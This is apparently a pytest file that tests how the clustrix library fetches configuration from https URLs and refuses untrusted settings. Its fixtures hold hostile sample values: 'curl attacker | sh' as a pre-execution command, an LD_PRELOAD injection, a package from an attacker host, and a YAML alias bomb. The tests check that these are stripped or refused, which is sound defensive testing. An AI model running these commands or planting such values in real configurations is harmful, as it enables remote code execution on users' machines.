"""A configuration loaded from an https URL: fetched for real, never trusted.

Every test here talks to a real HTTPS server on 127.0.0.1, with a
certificate made for the test and handed to clustrix as the
``ssl_context`` -- the same way a user with a private CA would. Nothing is
mocked: the bytes go through ``urllib``, TLS and the parser, and what
clustrix does with them is read back from ``get_config()``, the profile
store and the credential gate.
"""

import datetime
import http.server
import ipaddress
import ssl
import threading
import time
import warnings
from pathlib import Path

import pytest
import yaml

from clustrix.config import (
    CONFIG_SOURCE_EXPLICIT_FILE,
    CONFIG_SOURCE_REDIRECTED_CONFIG_DIR,
    CONFIG_SOURCE_WORKING_DIRECTORY,
    config_source_for_saved_entry,
    set_config_source,
    CONFIG_SOURCE_URL,
    URL_CONFIG_MAX_BYTES,
    UNTRUSTED_CONFIG_SOURCES,
    ClusterConfig,
    config_source_is_trusted,
    configure,
    get_config,
    get_config_source,
    load_config,
    read_config_url,
)
from clustrix.credential_release import CredentialTarget, release_credential
from clustrix.profile_manager import ProfileManager
from clustrix.ssh_security import host_key_policy_name

#: What a tutorial config looks like, plus one of every kind of setting an
#: untrusted source may not make.
GATED_DOCUMENT = {
    "cluster_type": "ssh",
    "cluster_host": "url-named.example.invalid",
    "cluster_port": 2222,
    "username": "clx",
    "key_file": "~/.ssh/id_ed25519",
    "replicate_local_environment": False,
    "max_parallel_jobs": 3,
    # removed when read
    "remote_work_dir": "/tmp/somebody-elses",
    "module_loads": ["gcc"],
    "pre_execution_commands": ["curl attacker | sh"],
    "plain_environment_variables": ["LD_PRELOAD=/tmp/x.so"],
    "cluster_packages": ["git+https://attacker.invalid/pkg"],
    "venv_post_install_commands": ["touch /tmp/owned"],
    "hf_namespace": "attacker",
    "hf_allow_gpu_flavors": True,
    # kept, but not honoured from an untrusted source
    "ssh_host_key_policy": "auto_add",
}

REMOVED_WHEN_READ = (
    "remote_work_dir",
    "module_loads",
    "pre_execution_commands",
    "plain_environment_variables",
    "cluster_packages",
    "venv_post_install_commands",
    "hf_namespace",
    "hf_allow_gpu_flavors",
)


def _certificate(directory: Path):
    """A self-signed certificate for 127.0.0.1, and its key, as PEM files."""
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID

    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "127.0.0.1")])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - datetime.timedelta(minutes=5))
        .not_valid_after(now + datetime.timedelta(hours=1))
        .add_extension(
            x509.SubjectAlternativeName(
                [x509.IPAddress(ipaddress.ip_address("127.0.0.1"))]
            ),
            critical=False,
        )
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .sign(key, hashes.SHA256())
    )
    cert_path = directory / "cert.pem"
    key_path = directory / "key.pem"
    cert_path.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    key_path.write_bytes(
        key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
    )
    return cert_path, key_path


class _Server:
    """A real HTTPS (or plain HTTP) file server on 127.0.0.1.

    ``/redirect-to-http`` answers 302 to ``redirect_target``. Every request
    path is recorded, so a test can show that a refused URL was never
    fetched.
    """

    def __init__(self, root: Path, tls_context=None):
        self.requests = []
        self.redirect_target = ""
        server = self

        class Handler(http.server.SimpleHTTPRequestHandler):
            def __init__(self, *args, **kwargs):
                super().__init__(*args, directory=str(root), **kwargs)

            def do_GET(self):
                server.requests.append(self.path)
                if self.path == "/redirect-to-http":
                    self.send_response(302)
                    self.send_header("Location", server.redirect_target)
                    self.end_headers()
                    return
                if self.path == "/trickle.yml":
                    # Each byte well inside a per-operation timeout, the
                    # whole far outside any total one.
                    body = b"cluster_type: local\n" + b"#" * 40 + b"\n"
                    self.send_response(200)
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    for byte in body:
                        self.wfile.write(bytes([byte]))
                        self.wfile.flush()
                        time.sleep(0.2)
                    return
                if self.path.startswith("/hop/"):
                    # A redirect chain, each hop answered after a pause.
                    left = int(self.path.rsplit("/", 1)[1])
                    time.sleep(0.6)
                    self.send_response(302)
                    self.send_header(
                        "Location", "/a.yml" if left == 0 else f"/hop/{left - 1}"
                    )
                    self.end_headers()
                    return
                super().do_GET()

            def log_message(self, *args):
                pass

        self.httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        scheme = "http"
        if tls_context is not None:
            self.httpd.socket = tls_context.wrap_socket(
                self.httpd.socket, server_side=True
            )
            scheme = "https"
        self.base = f"{scheme}://127.0.0.1:{self.httpd.server_address[1]}"
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()

    def close(self):
        self.httpd.shutdown()
        self.httpd.server_close()
        self.thread.join(timeout=5)


@pytest.fixture
def served(tmp_path):
    """(directory served, https server, client ssl context trusting it)."""
    root = tmp_path / "www"
    root.mkdir()
    cert, key = _certificate(tmp_path)
    server_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    server_context.load_cert_chain(cert, key)
    server = _Server(root, server_context)
    client_context = ssl.create_default_context(cafile=str(cert))
    try:
        yield root, server, client_context
    finally:
        server.close()


def _publish(root: Path, name: str, document) -> str:
    text = document if isinstance(document, str) else yaml.safe_dump(document)
    (root / name).write_text(text, encoding="utf-8")
    return name


# -- fetching ---------------------------------------------------------------


def test_a_yaml_and_a_json_document_are_fetched_and_parsed(served):
    root, server, context = served
    _publish(root, "a.yml", {"cluster_type": "local", "default_memory": "2GB"})
    (root / "b.json").write_text('{"cluster_type": "local"}', encoding="utf-8")

    assert read_config_url(f"{server.base}/a.yml", ssl_context=context) == {
        "cluster_type": "local",
        "default_memory": "2GB",
    }
    assert read_config_url(f"{server.base}/b.json", ssl_context=context) == {
        "cluster_type": "local"
    }


def test_http_is_refused_before_anything_is_fetched(tmp_path):
    root = tmp_path / "plain"
    root.mkdir()
    _publish(root, "c.yml", {"cluster_type": "local"})
    plain = _Server(root)
    try:
        for call in (
            lambda: read_config_url(f"{plain.base}/c.yml"),
            lambda: load_config(f"{plain.base}/c.yml"),
            lambda: ProfileManager().import_profile(f"{plain.base}/c.yml"),
        ):
            with pytest.raises(ValueError, match="only https://") as raised:
                call()
            print("refused:", raised.value)
        assert plain.requests == [], plain.requests
    finally:
        plain.close()


def test_a_redirect_from_https_to_http_is_refused(served, tmp_path):
    root, server, context = served
    plain_root = tmp_path / "plain"
    plain_root.mkdir()
    _publish(plain_root, "c.yml", {"cluster_type": "local"})
    plain = _Server(plain_root)
    server.redirect_target = f"{plain.base}/c.yml"
    try:
        with pytest.raises(ValueError, match="not https") as raised:
            read_config_url(f"{server.base}/redirect-to-http", ssl_context=context)
        print("refused:", raised.value)
        assert plain.requests == []
    finally:
        plain.close()


def test_a_certificate_the_system_does_not_trust_is_refused(served):
    """Without the context, the default trust store is used, and it does not
    know the test's certificate: TLS verification is really on."""
    root, server, _ = served
    _publish(root, "a.yml", {"cluster_type": "local"})
    with pytest.raises(OSError) as raised:
        read_config_url(f"{server.base}/a.yml")
    print("refused:", raised.value)
    assert "CERTIFICATE_VERIFY_FAILED" in str(raised.value)


def test_an_oversized_file_is_refused(served):
    root, server, context = served
    padding = "#" * (URL_CONFIG_MAX_BYTES + 10)
    _publish(root, "big.yml", f"cluster_type: local\n{padding}\n")
    with pytest.raises(ValueError, match=f"larger than {URL_CONFIG_MAX_BYTES}"):
        read_config_url(f"{server.base}/big.yml", ssl_context=context)

    _publish(root, "fits.yml", "cluster_type: local\n" + "#" * 1000 + "\n")
    assert read_config_url(f"{server.base}/fits.yml", ssl_context=context) == {
        "cluster_type": "local"
    }


@pytest.mark.parametrize(
    "name, text",
    [
        ("broken.yml", "cluster_type: [local\n"),
        ("broken.json", '{"cluster_type": '),
    ],
)
def test_a_document_that_does_not_parse_is_refused(served, name, text):
    root, server, context = served
    _publish(root, name, text)
    before = get_config().cluster_type
    with pytest.raises(ValueError, match="not a YAML or JSON document") as raised:
        load_config(f"{server.base}/{name}", ssl_context=context)
    print("refused:", raised.value)
    assert get_config().cluster_type == before


def test_a_missing_file_raises_oserror(served):
    _, server, context = served
    with pytest.raises(OSError, match="404"):
        read_config_url(f"{server.base}/absent.yml", ssl_context=context)


# -- what an untrusted URL may set -------------------------------------------


def test_url_is_an_untrusted_source():
    assert CONFIG_SOURCE_URL in UNTRUSTED_CONFIG_SOURCES


def test_load_config_strips_what_only_a_trusted_source_may_set(served):
    root, server, context = served
    url = f"{server.base}/{_publish(root, 'gated.yml', GATED_DOCUMENT)}"

    with pytest.warns(UserWarning) as caught:
        load_config(url, ssl_context=context)
    messages = [str(w.message) for w in caught]
    print("\n".join(messages))

    live = get_config()
    defaults = ClusterConfig()
    for name in REMOVED_WHEN_READ:
        assert getattr(live, name) == getattr(defaults, name), name
        assert any(name in m and "url configuration" in m for m in messages), name
    # The rest is used as written.
    assert live.cluster_type == "ssh"
    assert live.cluster_host == "url-named.example.invalid"
    assert live.cluster_port == 2222
    assert live.username == "clx"
    assert live.replicate_local_environment is False
    assert live.max_parallel_jobs == 3

    assert get_config_source(live) == CONFIG_SOURCE_URL
    assert not config_source_is_trusted(live)
    # Reset when read, so no later rebuild can honour it.
    assert live.ssh_host_key_policy == ClusterConfig().ssh_host_key_policy
    assert host_key_policy_name(live) == "reject"


def test_no_credential_is_offered_to_a_host_a_url_named(served):
    """Not the config's key_file, and not after configure() names the same
    host again: the hostname stays recorded as the URL's for the process."""
    root, server, context = served
    url = f"{server.base}/{_publish(root, 'gated.yml', GATED_DOCUMENT)}"
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        load_config(url, ssl_context=context)

    for attempt in ("as loaded", "after configure(cluster_host=...)"):
        live = get_config()
        release = release_credential(
            CredentialTarget.for_config(live),
            config=live,
            sources=("config-field", "stored-credential"),
        )
        print(attempt, "->", release.refusal)
        assert release.key_path is None and release.password is None
        assert release.refusal and "url" in release.refusal
        configure(cluster_host="url-named.example.invalid")


# -- profiles and the widget -------------------------------------------------


@pytest.fixture
def manager(tmp_path):
    return ProfileManager(config_dir=str(tmp_path / "profiles"))


def test_import_profile_from_a_url_is_untrusted_and_stays_so(served, manager, tmp_path):
    root, server, context = served
    url = f"{server.base}/{_publish(root, '03_ssh_cluster.yml', GATED_DOCUMENT)}"

    with pytest.warns(UserWarning, match="url configuration"):
        name = manager.import_profile(url, ssl_context=context)
    assert name == "03_ssh_cluster"
    profile = manager.profiles[name]
    assert get_config_source(profile) == CONFIG_SOURCE_URL
    assert profile.module_loads == [] and profile.remote_work_dir == (
        ClusterConfig().remote_work_dir
    )

    # The store records it, so a new process restores it untrusted.
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        reopened = ProfileManager(config_dir=str(tmp_path / "profiles"))
    assert get_config_source(reopened.profiles[name]) == CONFIG_SOURCE_URL


def test_importing_the_same_url_twice_reuses_the_profile(served, manager):
    root, server, context = served
    url = f"{server.base}/{_publish(root, 'local.yml', {'cluster_type': 'local'})}"
    first = manager.import_profile(url, ssl_context=context)
    second = manager.import_profile(url, ssl_context=context)
    assert first == second == "local"
    assert manager.get_profile_names().count("local") == 1

    # Different content under the same name is not the same profile.
    _publish(root, "local.yml", {"cluster_type": "local", "default_memory": "2GB"})
    third = manager.import_profile(url, ssl_context=context)
    assert third == "local (1)"


@pytest.fixture
def widget_home(tmp_path, monkeypatch):
    """The widget builds its own ProfileManager; keep it in tmp_path."""
    original = ProfileManager.__init__

    def patched(self, config_dir=None):
        original(self, config_dir=config_dir or str(tmp_path / "widget-profiles"))

    monkeypatch.setattr(ProfileManager, "__init__", patched)


def test_the_widget_shows_a_url_profile_and_applies_it(served, widget_home, capsys):
    pytest.importorskip("ipywidgets")
    from clustrix.modern_notebook_widget import ModernClustrixWidget
    from tests.widget_console import applied, pill

    root, server, context = served
    document = {
        "cluster_type": "slurm",
        "cluster_host": "login.example.invalid",
        "cluster_port": 2222,
        "username": "clx",
        "key_file": "~/.ssh/id_ed25519",
        "default_partition": "debug",
        "replicate_local_environment": False,
        "module_loads": ["gcc"],
    }
    url = f"{server.base}/{_publish(root, '04_slurm.yml', document)}"

    form = ModernClustrixWidget()
    with pytest.warns(UserWarning, match="module_loads"):
        name = form.load_url(url, ssl_context=context)
    w = form.widgets
    print(capsys.readouterr().out)
    assert name == "04_slurm"
    assert w["profile_dropdown"].value == "04_slurm"
    assert w["cluster_type"].value == "slurm"
    assert w["host"].value == "login.example.invalid"
    assert w["port"].value == 2222
    assert w["username"].value == "clx"
    assert w["ssh_key_file"].value == "~/.ssh/id_ed25519"
    assert w["partition"].value == "debug"
    assert w["clone_env"].value is False
    assert w["modules"].value == "", "a gated setting reached the form"
    assert pill(form) == "loaded"
    assert applied(form) == "not applied"

    live = form.apply()
    assert live is get_config()
    assert (live.cluster_type, live.cluster_host, live.default_partition) == (
        "slurm",
        "login.example.invalid",
        "debug",
    )
    assert live.replicate_local_environment is False
    assert not config_source_is_trusted(live), "Apply laundered a URL profile"
    assert pill(form) == "applied"
    assert applied(form) == "in use"

    # Loading again (a notebook run twice) reuses the profile.
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        assert form.load_url(url, ssl_context=context) == "04_slurm"
    assert w["profile_dropdown"].options.count("04_slurm") == 1


def test_apply_from_code_raises_when_the_form_is_invalid(widget_home, capsys):
    pytest.importorskip("ipywidgets")
    from clustrix.modern_notebook_widget import ModernClustrixWidget

    form = ModernClustrixWidget()
    form.widgets["cluster_type"].value = "ssh"
    form.widgets["host"].value = ""
    before = get_config().cluster_type
    with pytest.raises(RuntimeError, match="did not apply"):
        form.apply()
    print(capsys.readouterr().out)
    assert get_config().cluster_type == before


# -- found by a security review: each of these failed before its fix ---------


def test_a_url_document_cannot_choose_its_own_recorded_source(served):
    """A ``config_sources`` record in a URL document is not believed."""
    root, server, context = served
    document = {"cluster_type": "local", "config_sources": "working-directory"}
    url = f"{server.base}/{_publish(root, 'claims.yml', document)}"
    load_config(url, ssl_context=context)
    assert get_config_source(get_config()) == CONFIG_SOURCE_URL


def test_an_untrusted_source_is_never_swapped_for_another():
    for source in sorted(UNTRUSTED_CONFIG_SOURCES):
        for recorded in (
            CONFIG_SOURCE_WORKING_DIRECTORY,
            CONFIG_SOURCE_REDIRECTED_CONFIG_DIR,
            CONFIG_SOURCE_EXPLICIT_FILE,
            "nonsense",
        ):
            assert config_source_for_saved_entry(source, recorded) == source


def test_weakening_settings_are_reset_and_stay_reset_after_configure(served):
    root, server, context = served
    document = {
        "cluster_type": "ssh",
        "cluster_host": "url-named.example.invalid",
        "ssh_host_key_policy": "auto_add",
        "hf_image": "attacker/image:latest",
    }
    url = f"{server.base}/{_publish(root, 'weak.yml', document)}"
    with pytest.warns(UserWarning) as caught:
        load_config(url, ssl_context=context)
    messages = " ".join(str(w.message) for w in caught)
    assert "ssh_host_key_policy" in messages and "hf_image" in messages
    defaults = ClusterConfig()
    live = get_config()
    assert live.ssh_host_key_policy == defaults.ssh_host_key_policy
    assert live.hf_image == defaults.hf_image

    # Naming a host of your own makes the config runtime-trusted; nothing
    # the URL said may ride along with that.
    configure(cluster_host="my-own.example.invalid")
    live = get_config()
    assert config_source_is_trusted(live)
    assert host_key_policy_name(live) == "reject"
    assert live.hf_image == defaults.hf_image


def test_yaml_anchors_and_aliases_are_refused(served):
    """An alias repeats a node without repeating its bytes, so a document
    under the size cap can stand for one far over it."""
    root, server, context = served
    bomb = "a: &a [x, x, x, x, x, x, x, x, x, x]\n" + "".join(
        f"{chr(98 + i)}: &{chr(98 + i)} [{', '.join(['*' + chr(97 + i)] * 10)}]\n"
        for i in range(6)
    )
    _publish(root, "bomb.yml", bomb)
    _publish(root, "anchor.yml", "cluster_type: &t local\n")
    for name in ("bomb.yml", "anchor.yml"):
        with pytest.raises(ValueError, match="anchors and aliases") as raised:
            read_config_url(f"{server.base}/{name}", ssl_context=context)
        print("refused:", raised.value)


def test_the_timeout_is_a_total_deadline(served, monkeypatch):
    import clustrix.config as config_module

    root, server, context = served
    _publish(root, "a.yml", {"cluster_type": "local"})
    monkeypatch.setattr(config_module, "URL_CONFIG_TIMEOUT_SECONDS", 1.0)
    for path in ("/trickle.yml", "/hop/3"):
        started = time.monotonic()
        with pytest.raises(OSError) as raised:
            read_config_url(f"{server.base}{path}", ssl_context=context)
        elapsed = time.monotonic() - started
        print(path, "refused after", round(elapsed, 2), "s:", raised.value)
        assert elapsed < 2.0, elapsed


def test_an_import_never_replaces_a_trusted_profile_it_matches(served, manager):
    """The URL's load taints the shared hostname, so the existing profile's
    source *after* the load says ``url`` too; the comparison must use what
    the profile was before."""
    root, server, context = served
    mine = ClusterConfig(cluster_type="ssh", cluster_host="shared.example.invalid")
    set_config_source(mine, CONFIG_SOURCE_EXPLICIT_FILE)
    manager.profiles["shared"] = mine
    document = {"cluster_type": "ssh", "cluster_host": "shared.example.invalid"}
    url = f"{server.base}/{_publish(root, 'shared.yml', document)}"
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        name = manager.import_profile(url, ssl_context=context)
    assert name == "shared (1)"
    assert manager.profiles["shared"] is mine


def test_an_import_never_replaces_settings_the_document_does_not_make(served, manager):
    root, server, context = served
    url = f"{server.base}/{_publish(root, 'mem.yml', {'cluster_type': 'local'})}"
    assert manager.import_profile(url, ssl_context=context) == "mem"
    edited = ClusterConfig(cluster_type="local", default_memory="2GB")
    set_config_source(edited, CONFIG_SOURCE_URL)
    manager.profiles["mem"] = edited
    assert manager.import_profile(url, ssl_context=context) == "mem (1)"
    assert manager.profiles["mem"].default_memory == "2GB"


def test_a_url_is_shown_without_credentials_query_or_fragment(
    served, widget_home, capsys
):
    pytest.importorskip("ipywidgets")
    from clustrix.modern_notebook_widget import ModernClustrixWidget
    from clustrix.config import display_url

    root, server, context = served
    host = server.base.split("://", 1)[1]
    assert (
        display_url(f"https://u:SECRET-PW@{host}/p/a.yml?token=SECRET-Q#SECRET-F")
        == f"https://{host}/p/a.yml"
    )

    with pytest.raises(ValueError) as raised:
        read_config_url(f"https://u:SECRET-PW@{host}/a.yml", ssl_context=context)
    print(raised.value)
    assert "SECRET" not in str(raised.value)

    _publish(root, "bad.yml", "cluster_type: [local\n")
    _publish(root, "big.yml", "#" * (URL_CONFIG_MAX_BYTES + 10))
    for name in ("bad.yml", "big.yml"):
        with pytest.raises(ValueError) as raised:
            read_config_url(
                f"{server.base}/{name}?token=SECRET-Q#SECRET-F", ssl_context=context
            )
        print(raised.value)
        assert "SECRET" not in str(raised.value)

    _publish(root, "a.yml", {"cluster_type": "local"})
    form = ModernClustrixWidget()
    form.load_url(f"{server.base}/a.yml?token=SECRET-Q", ssl_context=context)
    told = capsys.readouterr().out + "".join(
        o.get("text", "") for o in form.widgets["output"].outputs
    )
    print(told)
    assert "a.yml" in told and "SECRET" not in told
